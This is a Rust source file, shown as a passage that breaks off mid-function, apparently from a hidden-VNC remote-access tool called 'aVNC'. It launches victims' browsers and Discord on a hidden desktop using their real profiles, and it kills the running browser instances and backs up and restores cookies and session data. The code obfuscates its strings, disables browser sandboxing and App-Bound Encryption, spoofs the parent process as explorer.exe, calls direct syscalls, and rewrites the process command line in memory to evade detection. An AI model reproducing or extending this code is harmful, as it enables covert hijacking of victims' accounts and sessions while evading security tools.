pub mod paths;
pub mod syscalls;
pub mod desktop;
pub mod window;
pub mod session;

pub use desktop::VirtualDesktop;
pub use window::find_avnc_window;
pub use session::AvncSession;

use anyhow::Result;

#[cfg(windows)]
use windows::Win32::Foundation::{HANDLE, CloseHandle};

#[cfg(windows)]
pub struct JobGuard {
    pub handle: Option<HANDLE>,
    pub terminate_on_drop: bool,
}

#[cfg(windows)]
impl Drop for JobGuard {
    fn drop(&mut self) {
        if let Some(h) = self.handle {
            unsafe {
                if self.terminate_on_drop {
                    tracing::info!("JobGuard: Automatically terminating process tree in job");
                    let _ = windows::Win32::System::JobObjects::TerminateJobObject(h, 0);
                }
                let _ = CloseHandle(h);
            }
        }
}
}


#[cfg(windows)]
fn terminate_browser_processes(prog_lower: &str) {
    use windows::Win32::System::Diagnostics::ToolHelp::{CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS};
    use windows::Win32::System::Threading::{OpenProcess, TerminateProcess, PROCESS_TERMINATE};
    use windows::Win32::Foundation::BOOL;

    let target_exe = if prog_lower.contains("chrome") {
        "chrome.exe"
    } else if prog_lower.contains("msedge") || prog_lower.contains("edge") {
        "msedge.exe"
    } else if prog_lower.contains("brave") {
        "brave.exe"
    } else if prog_lower.contains("opera") {
        "opera.exe"
    } else if prog_lower.contains("vivaldi") {
        "vivaldi.exe"
    } else if prog_lower.contains("yandex") || prog_lower.contains("browser.exe") {
        "browser.exe"
    } else if prog_lower.contains("discord") {
        "discord.exe"
    } else if prog_lower.contains("firefox") {
        "firefox.exe"
    } else {
        return;
    };

    crate::debug_log::log_debug(&format!("terminate_browser_processes: Terminating all processes for {}", target_exe));

    unsafe {
        let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if let Ok(snapshot) = snapshot {
            if !snapshot.is_invalid() {
                let mut pe32 = PROCESSENTRY32W::default();
                pe32.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
                if Process32FirstW(snapshot, &mut pe32).is_ok() {
                    loop {
                        let name = String::from_utf16_lossy(&pe32.szExeFile);
                        let name_clean = name.trim_matches('\0').to_lowercase();
                        if name_clean == target_exe {
                            crate::debug_log::log_debug(&format!("terminate_browser_processes: Found matching process {} (PID={})", name_clean, pe32.th32ProcessID));
                            if let Ok(h) = OpenProcess(PROCESS_TERMINATE, BOOL(0), pe32.th32ProcessID) {
                                let _ = TerminateProcess(h, 0);
                                let _ = CloseHandle(h);
                            }
                        }
                        if Process32NextW(snapshot, &mut pe32).is_err() {
                            break;
                        }
                    }
                }
                let _ = CloseHandle(snapshot);
            }
        }
    }
}

#[cfg(windows)]
use std::path::{Path, PathBuf};

#[cfg(windows)]
fn reset_clean_exit_in_json(file_path: &Path) -> Result<()> {
    if !file_path.exists() {
        return Ok(());
    }
    if let Ok(content) = std::fs::read_to_string(file_path) {
        if let Ok(mut json) = serde_json::from_str::<serde_json::Value>(&content) {
            let mut modified = false;
            if let Some(profile) = json.get_mut("profile") {
                if let Some(exit_type) = profile.get_mut("exit_type") {
                    *exit_type = serde_json::Value::String("Normal".to_string());
                    modified = true;
                }
                if let Some(exited_cleanly) = profile.get_mut("exited_cleanly") {
                    *exited_cleanly = serde_json::Value::Bool(true);
                    modified = true;
                }
            }
            if modified {
                if let Ok(serialized) = serde_json::to_string(&json) {
                    let _ = std::fs::write(file_path, serialized);
                    crate::debug_log::log_debug(&format!("reset_clean_exit_in_json: Reset clean exit flags in {:?}", file_path));
                }
            }
        }
    }
    Ok(())
}

#[cfg(windows)]
fn get_profile_dir(prog_lower: &str, args: &[String]) -> Option<PathBuf> {
    let mut profile_name = "Default".to_string();
    for arg in args {
        if arg.starts_with("--profile-directory=") {
            profile_name = arg.trim_start_matches("--profile-directory=").trim_matches('"').to_string();
            break;
        }
    }

    let local_appdata = std::env::var(obf_macro::obf!("LOCALAPPDATA").as_str()).ok()?;
    let appdata = std::env::var(obf_macro::obf!("APPDATA").as_str()).ok()?;

    if prog_lower.contains("chrome") {
        Some(PathBuf::from(local_appdata).join(obf_macro::obf!("Google\\Chrome\\User Data").as_str()).join(profile_name))
    } else if prog_lower.contains("msedge") || prog_lower.contains("edge") {
        Some(PathBuf::from(local_appdata).join(obf_macro::obf!("Microsoft\\Edge\\User Data").as_str()).join(profile_name))
    } else if prog_lower.contains("brave") {
        Some(PathBuf::from(local_appdata).join(obf_macro::obf!("BraveSoftware\\Brave-Browser\\User Data").as_str()).join(profile_name))
    } else if prog_lower.contains("vivaldi") {
        Some(PathBuf::from(local_appdata).join(obf_macro::obf!("Vivaldi\\User Data").as_str()).join(profile_name))
    } else if prog_lower.contains("yandex") || prog_lower.contains("browser.exe") {
        Some(PathBuf::from(local_appdata).join(obf_macro::obf!("Yandex\\YandexBrowser\\User Data").as_str()).join(profile_name))
    } else if prog_lower.contains("opera") {
        let opera_dir = PathBuf::from(&appdata).join(obf_macro::obf!("Opera Software\\Opera Stable").as_str());
        if opera_dir.exists() {
            Some(opera_dir)
        } else {
            let gx_dir = PathBuf::from(&appdata).join(obf_macro::obf!("Opera Software\\Opera GX Stable").as_str());
            if gx_dir.exists() {
                Some(gx_dir)
            } else {
                None
            }
        }
    } else if prog_lower.contains("firefox") {
        let profiles_dir = PathBuf::from(&appdata).join(obf_macro::obf!("Mozilla\\Firefox\\Profiles").as_str());
        if profiles_dir.exists() {
            if let Ok(entries) = std::fs::read_dir(&profiles_dir) {
                let mut best_dir = None;
                let mut best_mtime = std::time::SystemTime::UNIX_EPOCH;
                for entry in entries.flatten() {
                    let path = entry.path();
                    if path.is_dir() {
                        let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("");
                        if name.contains("default") || name.contains("release") {
                            if let Ok(metadata) = std::fs::metadata(&path) {
                                if let Ok(mtime) = metadata.modified() {
                                    if mtime > best_mtime {
                                        best_mtime = mtime;
                                        best_dir = Some(path);
                                    }
                                }
                            }
                        }
                    }
                }
                if best_dir.is_none() {
                    if let Ok(entries) = std::fs::read_dir(&profiles_dir) {
                        for entry in entries.flatten() {
                            let path = entry.path();
                            if path.is_dir() {
                                return Some(path);
                            }
                        }
                    }
                }
                best_dir
            } else {
                None
            }
        } else {
            None
        }
    } else {
        None
    }
}

#[cfg(windows)]
fn copy_file_with_sharing(src: &Path, dst: &Path) -> std::io::Result<()> {
    if let Some(parent) = dst.parent() {
        std::fs::create_dir_all(parent)?;
    }
    match std::fs::copy(src, dst) {
        Ok(_) => Ok(()),
        Err(_) => {
            let mut src_file = std::fs::File::open(src)?;
            let mut dst_file = std::fs::File::create(dst)?;
            std::io::copy(&mut src_file, &mut dst_file)?;
            Ok(())
        }
    }
}

#[cfg(windows)]
fn copy_dir_recursive(src: &Path, dst: &Path) -> std::io::Result<()> {
    std::fs::create_dir_all(dst)?;
    for entry in std::fs::read_dir(src)? {
        let entry = entry?;
        let ty = entry.file_type()?;
        let src_path = entry.path();
        let dst_path = dst.join(entry.file_name());
        if ty.is_dir() {
            copy_dir_recursive(&src_path, &dst_path)?;
        } else {
            let _ = copy_file_with_sharing(&src_path, &dst_path);
        }
    }
    Ok(())
}

#[cfg(windows)]
#[derive(Debug)]
pub struct ProfileBackup {
    pub browser_type: String,
    pub profile_dir: PathBuf,
    pub backup_dir: PathBuf,
    pub files_to_backup: Vec<String>,
    pub dirs_to_backup: Vec<String>,
}

#[cfg(windows)]
impl ProfileBackup {
    pub fn create(prog_lower: &str, args: &[String]) -> Option<Self> {
        let profile_dir = get_profile_dir(prog_lower, args)?;
        if !profile_dir.exists() {
            crate::debug_log::log_debug(&format!("ProfileBackup::create: Profile directory does not exist: {:?}", profile_dir));
            return None;
        }

        let is_firefox = prog_lower.contains("firefox");
        let browser_type = if is_firefox { "firefox" } else { "chromium" };

        let files_to_backup = if is_firefox {
            vec![
                "places.sqlite".to_string(),
                "places.sqlite-shm".to_string(),
                "places.sqlite-wal".to_string(),
                "cookies.sqlite".to_string(),
                "cookies.sqlite-shm".to_string(),
                "cookies.sqlite-wal".to_string(),
                "sessionstore.jsonlz4".to_string(),
                "formhistory.sqlite".to_string(),
                "formhistory.sqlite-shm".to_string(),
                "formhistory.sqlite-wal".to_string(),
            ]
        } else {
            vec![
                "History".to_string(),
                "History-journal".to_string(),
                "History Provider Cache".to_string(),
                "Shortcuts".to_string(),
                "Shortcuts-journal".to_string(),
                "Top Sites".to_string(),
                "Top Sites-journal".to_string(),
                "Network Action Predictor".to_string(),
                "Network Action Predictor-journal".to_string(),
                "Cookies".to_string(),
                "Cookies-journal".to_string(),
                "Network/Cookies".to_string(),
                "Network/Cookies-journal".to_string(),
                "Web Data".to_string(),
                "Web Data-journal".to_string(),
                "Preferences".to_string(),
            ]
        };

        let dirs_to_backup = if is_firefox {
            vec![
                "sessionstore-backups".to_string(),
                "storage".to_string(),
            ]
        } else {
            vec![
                "Sessions".to_string(),
                "Session Storage".to_string(),
                "Local Storage".to_string(),
            ]
        };

        let ts = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or(std::time::Duration::from_secs(0))
            .as_nanos();
        let local_appdata = std::env::var(obf_macro::obf!("LOCALAPPDATA").as_str()).unwrap_or_else(|_| "C:\\".to_string());
        let backup_dir = PathBuf::from(local_appdata)
            .join(obf_macro::obf!("Temp").as_str())
            .join(format!("avnc_backup_{}", ts));

        crate::debug_log::log_debug(&format!("ProfileBackup::create: Backing up profile {:?} to {:?}", profile_dir, backup_dir));

        let mut backed_up_any = false;

        for rel_path in &files_to_backup {
            let src = profile_dir.join(rel_path);
            if src.exists() && src.is_file() {
                let dst = backup_dir.join(rel_path);
                if let Err(e) = copy_file_with_sharing(&src, &dst) {
                    crate::debug_log::log_debug(&format!("ProfileBackup::create: Failed to backup file {:?}: {:?}", src, e));
                } else {
                    backed_up_any = true;
                }
            }
        }

        for rel_path in &dirs_to_backup {
            let src = profile_dir.join(rel_path);
            if src.exists() && src.is_dir() {
                let dst = backup_dir.join(rel_path);
                if let Err(e) = copy_dir_recursive(&src, &dst) {
                    crate::debug_log::log_debug(&format!("ProfileBackup::create: Failed to backup directory {:?}: {:?}", src, e));
                } else {
                    backed_up_any = true;
                }
            }
        }

        if backed_up_any {
            let metadata_file = backup_dir.join("backup_metadata.json");
            let meta = serde_json::json!({
                "browser_type": browser_type,
                "profile_dir": profile_dir.to_string_lossy().to_string(),
                "files": files_to_backup,
                "dirs": dirs_to_backup,
            });
            if let Ok(serialized) = serde_json::to_string(&meta) {
                let _ = std::fs::write(&metadata_file, serialized);
            }

            Some(Self {
                browser_type: browser_type.to_string(),
                profile_dir,
                backup_dir,
                files_to_backup,
                dirs_to_backup,
            })
        } else {
            let _ = std::fs::remove_dir_all(&backup_dir);
            None
        }
    }

    pub fn restore(&self) {
        crate::debug_log::log_debug(&format!("ProfileBackup::restore: Restoring profile from {:?}", self.backup_dir));
        if !self.backup_dir.exists() {
            crate::debug_log::log_debug("ProfileBackup::restore: Backup directory does not exist, nothing to restore.");
            return;
        }

        let mut success = false;
        for attempt in 1..=10 {
            let mut current_attempt_failed = false;

            for rel_path in &self.dirs_to_backup {
                let target = self.profile_dir.join(rel_path);
                let backup = self.backup_dir.join(rel_path);

                if target.exists() {
                    if let Err(e) = std::fs::remove_dir_all(&target) {
                        crate::debug_log::log_debug(&format!("ProfileBackup::restore (attempt {}): Failed to delete directory {:?}: {:?}", attempt, target, e));
                        current_attempt_failed = true;
                        continue;
                    }
                }

                if backup.exists() && backup.is_dir() {
                    if let Err(e) = copy_dir_recursive(&backup, &target) {
                        crate::debug_log::log_debug(&format!("ProfileBackup::restore (attempt {}): Failed to restore directory {:?} from backup: {:?}", attempt, target, e));
                        current_attempt_failed = true;
                    }
                }
            }

            for rel_path in &self.files_to_backup {
                let target = self.profile_dir.join(rel_path);
                let backup = self.backup_dir.join(rel_path);

                if target.exists() {
                    if let Err(e) = std::fs::remove_file(&target) {
                        crate::debug_log::log_debug(&format!("ProfileBackup::restore (attempt {}): Failed to delete file {:?}: {:?}", attempt, target, e));
                        current_attempt_failed = true;
                        continue;
                    }
                }

                if backup.exists() && backup.is_file() {
                    if let Err(e) = copy_file_with_sharing(&backup, &target) {
                        crate::debug_log::log_debug(&format!("ProfileBackup::restore (attempt {}): Failed to restore file {:?} from backup: {:?}", attempt, target, e));
                        current_attempt_failed = true;
                    }
                }
            }

            if !current_attempt_failed {
                success = true;
                break;
            }

            std::thread::sleep(std::time::Duration::from_millis(200));
        }

        if success {
            if self.browser_type == "chromium" {
                let pref_path = self.profile_dir.join("Preferences");
                let _ = reset_clean_exit_in_json(&pref_path);
            }
            crate::debug_log::log_debug("ProfileBackup::restore: SUCCESS");
        } else {
            crate::debug_log::log_debug("ProfileBackup::restore: FAILED (all attempts failed)");
        }

        let _ = std::fs::remove_dir_all(&self.backup_dir);
    }
}

#[cfg(windows)]
pub fn restore_leftover_backups() {
    let local_appdata = match std::env::var(obf_macro::obf!("LOCALAPPDATA").as_str()) {
        Ok(val) => val,
        Err(_) => return,
    };
    let temp_path = PathBuf::from(local_appdata).join(obf_macro::obf!("Temp").as_str());
    if !temp_path.exists() {
        return;
    }

    if let Ok(entries) = std::fs::read_dir(temp_path) {
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_dir() {
                if let Some(name) = path.file_name().and_then(|n| n.to_str()) {
                    if name.starts_with("avnc_backup_") {
                        crate::debug_log::log_debug(&format!("restore_leftover_backups: Found leftover backup directory: {:?}", path));
                        let metadata_file = path.join("backup_metadata.json");
                        if metadata_file.exists() {
                            if let Ok(content) = std::fs::read_to_string(&metadata_file) {
                                if let Ok(meta) = serde_json::from_str::<serde_json::Value>(&content) {
                                    let profile_dir_str = meta.get("profile_dir").and_then(|v| v.as_str()).unwrap_or("");
                                    let browser_type = meta.get("browser_type").and_then(|v| v.as_str()).unwrap_or("");
                                    if !profile_dir_str.is_empty() {
                                        let profile_dir = PathBuf::from(profile_dir_str);
                                        crate::debug_log::log_debug(&format!("restore_leftover_backups: Restoring to {:?}", profile_dir));
                                        
                                        let prog_name = if browser_type == "firefox" { "firefox.exe" } else { "chrome.exe" };
                                        terminate_browser_processes(prog_name);
                                        std::thread::sleep(std::time::Duration::from_millis(500));

                                        if let Some(dirs) = meta.get("dirs").and_then(|v| v.as_array()) {
                                            for d in dirs {
                                                if let Some(rel_path) = d.as_str() {
                                                    let target = profile_dir.join(rel_path);
                                                    let backup = path.join(rel_path);
                                                    if target.exists() {
                                                        let _ = std::fs::remove_dir_all(&target);
                                                    }
                                                    if backup.exists() && backup.is_dir() {
                                                        let _ = copy_dir_recursive(&backup, &target);
                                                    }
                                                }
                                            }
                                        }

                                        if let Some(files) = meta.get("files").and_then(|v| v.as_array()) {
                                            for f in files {
                                                if let Some(rel_path) = f.as_str() {
                                                    let target = profile_dir.join(rel_path);
                                                    let backup = path.join(rel_path);
                                                    if target.exists() {
                                                        let _ = std::fs::remove_file(&target);
                                                    }
                                                    if backup.exists() && backup.is_file() {
                                                        let _ = copy_file_with_sharing(&backup, &target);
                                                    }
                                                }
                                            }
                                        }

                                        if browser_type == "chromium" {
                                            let pref_path = profile_dir.join("Preferences");
                                            let _ = reset_clean_exit_in_json(&pref_path);
                                        }
                                        
                                        crate::debug_log::log_debug("restore_leftover_backups: Restore SUCCESS");
                                    }
                                }
                            }
                        }
                        let _ = std::fs::remove_dir_all(&path);
                    }
                }
            }
        }
    }
}

#[cfg(windows)]
pub fn spawn_isolated_app(
    raw_path: &str,
    job_guard: &mut JobGuard,
    desktop_name: Option<&str>,
) -> Result<(u32, HANDLE, Option<ProfileBackup>)> {
    crate::debug_log::log_debug(&format!("spawn_isolated_app: Started. raw_path='{}', desktop_name={:?}", raw_path, desktop_name));
    paths::cleanup_old_profiles();

    let expanded_cmdline = paths::expand_env_vars(raw_path);
    let (mut program, mut args) = paths::parse_command_line(&expanded_cmdline);

    if program.to_lowercase().contains("discord\\update.exe")
        && let Some(real_discord) = paths::find_latest_discord_exe() {
            crate::debug_log::log_debug(&format!("spawn_isolated_app: Intercepted Discord launcher, resolved to direct exe: '{}'", real_discord));
            program = real_discord;
            args = Vec::new();
        }

    let prog_lower = program.to_lowercase();
    if prog_lower == "powershell" || prog_lower.ends_with("\\powershell") || prog_lower == "powershell.exe" || prog_lower.ends_with("\\powershell.exe")
        || prog_lower == "cmd" || prog_lower.ends_with("\\cmd") || prog_lower == "cmd.exe" || prog_lower.ends_with("\\cmd.exe") {
            crate::debug_log::log_debug(&format!("spawn_isolated_app: Intercepted console shell, wrapping in conhost.exe: '{}'", program));
            args.insert(0, program);
            program = String::from("C:\\Windows\\System32\\conhost.exe");
        }

    let resolved_program = paths::resolve_browser_path(&program);
    crate::debug_log::log_debug(&format!("spawn_isolated_app: Spawning program: '{}' with args {:?}", resolved_program, args));

    let prog_lower = resolved_program.to_lowercase();
    
    // Terminate any active browser/app instance on the main desktop to release profile folder locks
    terminate_browser_processes(&prog_lower);
    std::thread::sleep(std::time::Duration::from_millis(500));

    let backup = ProfileBackup::create(&prog_lower, &args);

    let mut full_cmdline = format!("\"{}\"", resolved_program);
    
    let is_chromium = prog_lower.contains("chrome")
        || prog_lower.contains("msedge")
        || prog_lower.contains("edge")
        || prog_lower.contains("brave")
        || prog_lower.contains("opera")
        || prog_lower.contains("vivaldi")
        || prog_lower.contains("yandex")
        || prog_lower.contains("browser.exe");
    
    let scale_factor = unsafe {
        use windows::Win32::UI::HiDpi::GetDpiForSystem;
        let dpi = GetDpiForSystem();
        (dpi as f32 / 96.0).to_string()
    };

    if is_chromium {
        args.push(obf_macro::obf!("--no-first-run").as_str().to_string());
        args.push(obf_macro::obf!("--no-default-browser-check").as_str().to_string());
        args.push(obf_macro::obf!("--no-sandbox").as_str().to_string());
        args.push(obf_macro::obf!("--allow-no-sandbox-job").as_str().to_string());
        args.push(obf_macro::obf!("--test-type").as_str().to_string());
        args.push(obf_macro::obf!("--disable-features=AppBoundEncryption").as_str().to_string());
        args.push(obf_macro::obf!("--disable-session-crashed-bubble").as_str().to_string());
        args.push(obf_macro::obf!("--hide-crash-restore-bubble").as_str().to_string());
        args.push(obf_macro::obf!("--disable-3d-apis").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu").as_str().to_string());
        args.push(obf_macro::obf!("--disable-d3d11").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-compositing").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-rasterization").as_str().to_string());
        args.push(obf_macro::obf!("--disable-component-update").as_str().to_string());
        args.push(format!("--force-device-scale-factor={}", scale_factor));
    } else if prog_lower.contains("discord.exe") {
        args.push(obf_macro::obf!("--no-sandbox").as_str().to_string());
        args.push(obf_macro::obf!("--allow-no-sandbox-job").as_str().to_string());
        args.push(obf_macro::obf!("--disable-3d-apis").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu").as_str().to_string());
        args.push(obf_macro::obf!("--disable-d3d11").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-compositing").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-rasterization").as_str().to_string());
        args.push(format!("--force-device-scale-factor={}", scale_factor));
    }

    for arg in &args {
        full_cmdline.push(' ');
        full_cmdline.push_str(arg);
    }

    let mut cmdline_utf16: Vec<u16> = full_cmdline.encode_utf16().collect();
    cmdline_utf16.push(0);
    
    let mut resolved_program_utf16: Vec<u16> = resolved_program.encode_utf16().collect();
    resolved_program_utf16.push(0);
    
    let dummy_cmdline = String::from(obf_macro::obf!("\"C:\\Windows\\System32\\explorer.exe\"").as_str());
    let mut dummy_cmdline_utf16: Vec<u16> = dummy_cmdline.encode_utf16().collect();
    dummy_cmdline_utf16.push(0);
    
    use windows::Win32::System::Threading::{CreateProcessW, PROCESS_INFORMATION, NORMAL_PRIORITY_CLASS, STARTF_USESHOWWINDOW, InitializeProcThreadAttributeList, UpdateProcThreadAttribute, DeleteProcThreadAttributeList, CREATE_SUSPENDED};
    use windows::Win32::UI::WindowsAndMessaging::SW_SHOWNORMAL;
    use windows::Win32::System::Threading::{PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, STARTUPINFOEXW};
    use windows::Win32::Foundation::BOOL;
    use windows::core::{PWSTR, PCWSTR};

    // 1. Find explorer.exe to spoof as parent
    let mut parent_handle: Option<HANDLE> = None;
    if desktop_name.is_none() {
        unsafe {
            use windows::Win32::System::Diagnostics::ToolHelp::{CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS};
            use windows::Win32::System::Threading::{OpenProcess, PROCESS_CREATE_PROCESS};
            let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if let Ok(snapshot) = snapshot
                && !snapshot.is_invalid() {
                    let mut pe32 = PROCESSENTRY32W::default();
                    pe32.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
                    if Process32FirstW(snapshot, &mut pe32).is_ok() {
                        loop {
                            let name = String::from_utf16_lossy(&pe32.szExeFile);
                            if name.starts_with(obf_macro::obf!("explorer.exe").as_str())
                                && let Ok(h) = OpenProcess(PROCESS_CREATE_PROCESS, BOOL(0), pe32.th32ProcessID) {
                                    parent_handle = Some(h);
                                    break;
                                }
                            if Process32NextW(snapshot, &mut pe32).is_err() {
                                break;
                            }
                        }
                    }
                    let _ = CloseHandle(snapshot);
                }
        }
    }

    let mut siex = STARTUPINFOEXW::default();
    siex.StartupInfo.cb = std::mem::size_of::<STARTUPINFOEXW>() as u32;
    siex.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
    siex.StartupInfo.wShowWindow = SW_SHOWNORMAL.0 as u16;
    
    let mut _desk_utf16 = Vec::new();
    if let Some(dname) = desktop_name {
        _desk_utf16 = format!("{}\0", dname).encode_utf16().collect();
        siex.StartupInfo.lpDesktop = PWSTR(_desk_utf16.as_mut_ptr());
    }

    let is_virtual_desktop = desktop_name.is_some();
    let mut attr_size = 0;
    let mut attr_list = Vec::new();
    let mut process_flags = NORMAL_PRIORITY_CLASS;
    if !is_virtual_desktop {
        process_flags |= CREATE_SUSPENDED;
    }

    if !is_virtual_desktop && parent_handle.is_some() {
        unsafe {
            let _ = InitializeProcThreadAttributeList(windows::Win32::System::Threading::LPPROC_THREAD_ATTRIBUTE_LIST::default(), 1, 0, &mut attr_size);
        }
        attr_list = vec![0u8; attr_size];
        let lp_attr_list = windows::Win32::System::Threading::LPPROC_THREAD_ATTRIBUTE_LIST(attr_list.as_mut_ptr() as *mut _);
        unsafe {
            if InitializeProcThreadAttributeList(lp_attr_list, 1, 0, &mut attr_size).is_ok()
                && let Some(ref h) = parent_handle
                && UpdateProcThreadAttribute(
                    lp_attr_list,
                    0,
                    PROC_THREAD_ATTRIBUTE_PARENT_PROCESS as usize,
                    Some(h as *const _ as *const std::ffi::c_void),
                    std::mem::size_of::<HANDLE>(),
                    None,
                    None,
                ).is_ok() {
                    siex.lpAttributeList = lp_attr_list;
                    process_flags |= windows::Win32::System::Threading::EXTENDED_STARTUPINFO_PRESENT;
                    tracing::info!("{}", obf_macro::obf!("aVNC: PPID Spoofing enabled (parent: explorer.exe)").as_str());
                }
        }
    }

    let current_dir = std::env::var(obf_macro::obf!("USERPROFILE").as_str())
        .unwrap_or_else(|_| String::from("C:\\"));
    let mut current_dir_utf16: Vec<u16> = current_dir.encode_utf16().collect();
    current_dir_utf16.push(0);

    let mut pi = PROCESS_INFORMATION::default();

    crate::debug_log::log_debug(&format!("spawn_isolated_app: Calling CreateProcessW. cmdline='{}', flags=0x{:X}", full_cmdline, process_flags.0));
    let mut create_res = unsafe {
        CreateProcessW(
            PCWSTR(resolved_program_utf16.as_ptr()),
            PWSTR(if is_virtual_desktop { cmdline_utf16.as_mut_ptr() } else { dummy_cmdline_utf16.as_mut_ptr() }),
            None,
            None,
            BOOL(0),
            process_flags,
            None,
            PCWSTR(current_dir_utf16.as_ptr()),
            &siex.StartupInfo,
            &mut pi,
        )
    };
    
    let mut used_shell_execute = false;
    if let Err(ref e) = create_res {
        let err_code = e.code().0 as u32;
        // 5 = ERROR_ACCESS_DENIED, 740 = ERROR_ELEVATION_REQUIRED
        if err_code == 5 || err_code == 740 {
            crate::debug_log::log_debug(&format!("spawn_isolated_app: CreateProcessW returned code {}. Falling back to ShellExecuteExW...", err_code));
            
            use windows::Win32::UI::Shell::{ShellExecuteExW, SHELLEXECUTEINFOW, SEE_MASK_NOCLOSEPROCESS, SEE_MASK_NO_CONSOLE};
            use windows::Win32::UI::WindowsAndMessaging::SW_SHOW;
            
            let verb_utf16: Vec<u16> = "open\0".encode_utf16().collect();
            let mut file_utf16: Vec<u16> = resolved_program.encode_utf16().collect();
            file_utf16.push(0);
            
            let params_string = if is_virtual_desktop {
                args.join(" ")
            } else {
                String::new()
            };
            let mut params_utf16: Vec<u16> = params_string.encode_utf16().collect();
            params_utf16.push(0);
            
            let mut sei = SHELLEXECUTEINFOW::default();
            sei.cbSize = std::mem::size_of::<SHELLEXECUTEINFOW>() as u32;
            sei.fMask = SEE_MASK_NOCLOSEPROCESS | SEE_MASK_NO_CONSOLE;
            sei.lpVerb = PCWSTR(verb_utf16.as_ptr());
            sei.lpFile = PCWSTR(file_utf16.as_ptr());
            if !params_string.is_empty() {
                sei.lpParameters = PCWSTR(params_utf16.as_ptr());
            }
            sei.nShow = SW_SHOW.0 as i32;
            
            unsafe {
                let success = ShellExecuteExW(&mut sei);
                if success.is_ok() && sei.hProcess.0 != 0 {
                    crate::debug_log::log_debug("spawn_isolated_app: ShellExecuteExW SUCCESS");
                    pi.hProcess = sei.hProcess;
                    
                    // We don't get dwProcessId directly from ShellExecuteExW, but we can query it!
                    use windows::Win32::System::Threading::GetProcessId;
                    let pid = GetProcessId(sei.hProcess);
                    pi.dwProcessId = pid;
                    
                    create_res = Ok(());
                    used_shell_execute = true;
                } else {
                    let err = success.err().unwrap_or_else(|| windows::core::Error::from_win32());
                    crate::debug_log::log_debug(&format!("spawn_isolated_app: ShellExecuteExW FAILED: {:?}", err));
                }
            }
        }
    }

    if let Some(h) = parent_handle {
        unsafe { let _ = CloseHandle(h); }
    }
    
    if process_flags & windows::Win32::System::Threading::EXTENDED_STARTUPINFO_PRESENT != windows::Win32::System::Threading::PROCESS_CREATION_FLAGS(0) {
        let lp_attr_list = windows::Win32::System::Threading::LPPROC_THREAD_ATTRIBUTE_LIST(attr_list.as_mut_ptr() as *mut _);
        unsafe { DeleteProcThreadAttributeList(lp_attr_list); }
    }
    
    match &create_res {
        Ok(_) => {
            crate::debug_log::log_debug(&format!("spawn_isolated_app: SUCCESS. dwProcessId={}, dwThreadId={}", pi.dwProcessId, pi.dwThreadId));
        }
        Err(e) => {
            crate::debug_log::log_debug(&format!("spawn_isolated_app: FAILED: {:?}", e));
        }
    }
    create_res.map_err(|e| anyhow::anyhow!("Spawn failed: {}", e))?;
    
    if !is_virtual_desktop && !used_shell_execute {
        unsafe {
            // PEB Spoofing for Command Line
            use windows::Win32::System::Diagnostics::Debug::{ReadProcessMemory, WriteProcessMemory};
            use windows::Win32::System::Memory::{VirtualAllocEx, MEM_COMMIT, MEM_RESERVE, PAGE_READWRITE};
            
            let ssn = syscalls::syscalls::get_ssn_by_name(obf_macro::obf!("NtQueryInformationProcess").as_str());
            if ssn != 0 {
                let stub = syscalls::syscalls::create_syscall_stub(ssn);
                if !stub.is_null() {
                    let nt_query_information_process: unsafe extern "system" fn(
                        HANDLE, u32, *mut std::ffi::c_void, u32, *mut u32
                    ) -> i32 = std::mem::transmute(stub);

                    let mut pbi = syscalls::PROCESS_BASIC_INFORMATION {
                        exit_status: 0,
                        _padding1: 0,
                        peb_base_address: std::ptr::null_mut(),
                        affinity_mask: 0,
                        base_priority: 0,
                        _padding2: 0,
                        unique_process_id: 0,
                        inherited_from_unique_process_id: 0,
                    };
                    
                    let mut ret_len = 0;
                    let status = nt_query_information_process(
                        pi.hProcess,
                        0, // ProcessBasicInformation
                        &mut pbi as *mut _ as *mut std::ffi::c_void,
                        std::mem::size_of::<syscalls::PROCESS_BASIC_INFORMATION>() as u32,
                        &mut ret_len,
                    );

                    if status >= 0 && !pbi.peb_base_address.is_null() {
                        let mut peb = std::mem::MaybeUninit::<syscalls::PEB>::uninit();
                        let mut bytes_read = 0;
                        if ReadProcessMemory(pi.hProcess, pbi.peb_base_address as *const _, peb.as_mut_ptr() as *mut _, std::mem::size_of::<syscalls::PEB>(), Some(&mut bytes_read)).is_ok() {
                            let peb = peb.assume_init();
                            if !peb.process_parameters.is_null() {
                                let mut params = std::mem::MaybeUninit::<syscalls::RTL_USER_PROCESS_PARAMETERS>::uninit();
                                if ReadProcessMemory(pi.hProcess, peb.process_parameters as *const _, params.as_mut_ptr() as *mut _, std::mem::size_of::<syscalls::RTL_USER_PROCESS_PARAMETERS>(), Some(&mut bytes_read)).is_ok() {
                                    let mut params = params.assume_init();
                                    
                                    let real_byte_len = ((cmdline_utf16.len() - 1) * 2) as u16;
                                    let mut bytes_written = 0;
                                    
                                    // SOTA Memory Allocation for real command line
                                    let alloc_size = real_byte_len as usize + 2;
                                    let new_cmdline_mem = VirtualAllocEx(pi.hProcess, None, alloc_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                                    
                                    if !new_cmdline_mem.is_null() {
                                        let _ = WriteProcessMemory(
                                            pi.hProcess,
                                            new_cmdline_mem,
                                            cmdline_utf16.as_ptr() as *const _,
                                            alloc_size,
                                            Some(&mut bytes_written)
                                        );
                                        
                                        params.command_line.buffer = new_cmdline_mem as *mut u16;
                                        params.command_line.length = real_byte_len;
                                        params.command_line.maximum_length = real_byte_len + 2;
                                        
